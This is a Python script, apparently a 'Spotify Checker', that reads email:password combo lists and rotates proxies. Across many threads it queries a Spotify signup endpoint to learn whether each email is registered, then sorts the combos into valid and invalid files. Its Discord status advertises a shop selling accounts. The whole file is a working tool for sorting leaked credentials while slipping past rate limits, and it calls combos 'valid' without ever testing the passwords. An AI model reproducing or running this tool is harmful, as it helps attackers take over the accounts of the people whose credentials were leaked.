import random
import time
import toml
import ctypes
import threading
import requests

from pypresence import Presence
from concurrent.futures import ThreadPoolExecutor, as_completed
from functools import wraps
from logmagix import Logger, Home

with open('input/config.toml') as f:
    config = toml.load(f)

DEBUG = config['dev'].get('Debug', False)

log = Logger(style=2)

def debug(func_or_message, *args, **kwargs) -> callable:
    if callable(func_or_message):
        @wraps(func_or_message)
        def wrapper(*args, **kwargs):
            result = func_or_message(*args, **kwargs)
            if DEBUG:
                log.debug(f"{func_or_message.__name__} returned: {result}")
            return result
        return wrapper
    else:
        if DEBUG:
            log.debug(f"Debug: {func_or_message}")

def debug_response(response) -> None:
    debug(response.headers)
    try:
        debug(response.text)
    except:
        debug(response.content)
    debug(response.status_code)

class Miscellaneous:
    def __init__(self):
        self.valid_file_lock = threading.Lock()
        self.invalid_file_lock = threading.Lock()
        self.accounts_file_lock = threading.Lock()
        
    @debug
    def get_proxies(self) -> dict:
        try:
            if config['dev'].get('Proxyless', False):
                return None
                
            with open('input/proxies.txt') as f:
                proxies = [line.strip() for line in f if line.strip()]
                if not proxies:
                    log.warning("No proxies available. Running in proxyless mode.")
                    return None
                
                proxy_choice = random.choice(proxies)
                proxy_dict = {
                    "http": f"http://{proxy_choice}",
                    "https": f"http://{proxy_choice}"
                }
                debug(f"Using proxy: {proxy_choice}")
                return proxy_dict
        except FileNotFoundError:
            log.failure("Proxy file not found. Running in proxyless mode.")
            return None

    @debug
    def remove_account(self, account_line: str) -> None:
        with self.accounts_file_lock:
            try:
                with open("input/accounts.txt", "r") as f:
                    accounts = f.readlines()
                
                with open("input/accounts.txt", "w") as f:
                    for acc in accounts:
                        if acc.strip() != account_line.strip():
                            f.write(acc)
            except Exception as e:
                log.failure(f"Error removing account from file: {e}")
    
    class Title:
        def __init__(self) -> None:
            self.running = False
            self._total = 0
            self._lock = threading.Lock()

        def start_title_updates(self, start_time) -> None:
            self.running = True
            def updater():
                while self.running:
                    self.update_title(start_time)
                    time.sleep(0.5)
            threading.Thread(target=updater, daemon=True).start()

        def stop_title_updates(self) -> None:
            self.running = False

        def update_title(self, start_time) -> None: 
            try:
                elapsed_time = round(time.time() - start_time, 2)
                with self._lock:
                    current_total = self._total
                title = f'Spotify Checker | Total: {current_total} | Time Elapsed: {elapsed_time}s'

                if hasattr(ctypes, 'windll'): # Se è Windows
                    ctypes.windll.kernel32.SetConsoleTitleW(title)
                else: # Se è Linux (CachyOS) o MacOS
                    print(f'\33]0;{title}\a', end='', flush=True)
                    
            except Exception as e:
                log.failure(f"Failed to update console title: {e}")

        def increment_total(self):
            with self._lock:
                self._total += 1
                return self._total

    class Status(threading.Thread):
        def __init__(self):
            threading.Thread.__init__(self, daemon=True)
            self.total_accounts = 0
            self.start_time = time.time()
            self.running = True
            self.RPC = None

        def stop(self):
            self.running = False
            if self.RPC:
                try:
                    self.RPC.close()
                except:
                    pass

        def run(self):
            try:
                client_id = "1345064270387216404"
                self.RPC = Presence(client_id)
                self.RPC.connect()
            except Exception as e:
                log.failure(f"Failed to connect RPC: {e}")
                pass

            while self.running:
                try:
                   
                    activity = {
                        "state": f"Generated: {self.total_accounts} accounts",
                        "details": "https://spotifyacc.mysellauth.com/",
                        "large_image": "spotify",
                        "large_text": "Spotify Account Checker",
                        "small_image": "logo",
                        "small_text": "discord.cyberious.xyz",
                        "start": int(self.start_time)
                    }

                    activity["buttons"] = [
                        {"label": "Discord Server", "url": "https://discord.cyberious.xyz"},
                        {"label": "Github", "url": "https://github.com/sexfrance"}
                    ]

                    self.RPC.update(**activity)
                    time.sleep(15)
                except Exception as e:
                    log.failure(f"RPC update error: {e}")
                    time.sleep(15)

class AccountChecker:
    def __init__(self, proxy_dict: str = None):
        self.session = requests.Session()
        self.session.headers = {
            'accept': '*/*',
            'accept-encoding': 'gzip, deflate, br',
        }
        
        self.session.proxies = proxy_dict
    
    def check(self, email: str) -> bool:
        response = self.session.get(f'https://spclient.wg.spotify.com/signup/public/v1/account?email={email}&key=bff58e9698f40080ec4f9ad97a2f21e0&validate=1')

        if response.status_code == 200:
            if response.json()['status'] == 20:
                return True
            else:
                return False
        else:
            log.failure(f"Failed to check {email[8]}... : {response.text}, {response.status_code}")
        
        return None
        

def check_account(email: str, password: str, Misc: Miscellaneous) -> bool:
    max_retries = config['dev'].get('MaxRetries', 3)
    retry_delay = 1
    account_line = f"{email}:{password}"
    
    for attempt in range(max_retries):
        try:
            proxies = Misc.get_proxies()
            Account_Checker = AccountChecker(proxies)
            verified = Account_Checker.check(email)
            
            if verified is not None:
                if verified:
                    with Misc.valid_file_lock:
                        with open("output/valid.txt", "a") as f:
                            f.write(f"{account_line}\n")
                            f.flush()  # Force write to disk
                    log.success(f"Valid Account: {email[:8]}... | {password[:8]}...")
                else:
                    with Misc.invalid_file_lock:
                        with open("output/invalid.txt", "a") as f:
                            f.write(f"{account_line}\n")
                            f.flush()  # Force write to disk
                    log.failure(f"Invalid Account: {email[:8]}... | {password[:8]}...")
                
                # Remove the account after successful verification
                Misc.remove_account(account_line)
                return True
                
        except Exception as e:
            if attempt < max_retries - 1:
                log.warning(f"Attempt {attempt + 1}/{max_retries} failed for {email[:8]}... : {str(e)}")
                time.sleep(retry_delay)
                retry_delay *= 2
                continue
            else:
                log.failure(f"All retries failed for {email[:8]}... : {str(e)}")
    
    return False

def main() -> None:
    try:
        start_time = time.time()
        
        # Initialize basic classes
        Misc = Miscellaneous()
        Banner = Home("Spotify Checker", align="center", credits="discord.cyberious.xyz")
        Banner.display()

        thread_count = config['dev'].get('Threads', 1)

        # Start updating the title
        title_updater = Misc.Title()
        title_updater.start_title_updates(start_time)
        
        # Initialize Status thread
        status = Misc.Status()
        status.start()

        # Create output directory if it doesn't exist
        import os
        os.makedirs("output", exist_ok=True)
        
        # Clear output files at start
        open("output/valid.txt", "w").close()
        open("output/invalid.txt", "w").close()

        # Read all accounts from the file
        with open("input/accounts.txt") as f:
            accounts = []
            for line in f:
                line = line.strip()
                if ':' in line:
                    parts = line.split(':')[:2]  # Only take first two parts
                    if len(parts) == 2:
                        accounts.append(parts)

        with ThreadPoolExecutor(max_workers=thread_count) as executor:
            futures = []

            for email, password in accounts:  # Now we can safely unpack
                futures.append(executor.submit(check_account, email, password, Misc))

            for future in as_completed(futures):
                try:
                    if future.result():
                        total = title_updater.increment_total()
                        status.total_accounts = total
                except Exception as e:
                    log.failure(f"Thread error: {e}")

    except KeyboardInterrupt:
        log.info("Process interrupted by user. Exiting...")
        status.stop()
    except Exception as e:
        log.failure(f"An unexpected error occurred: {e}")
        status.stop()

if __name__ == "__main__":
    main()
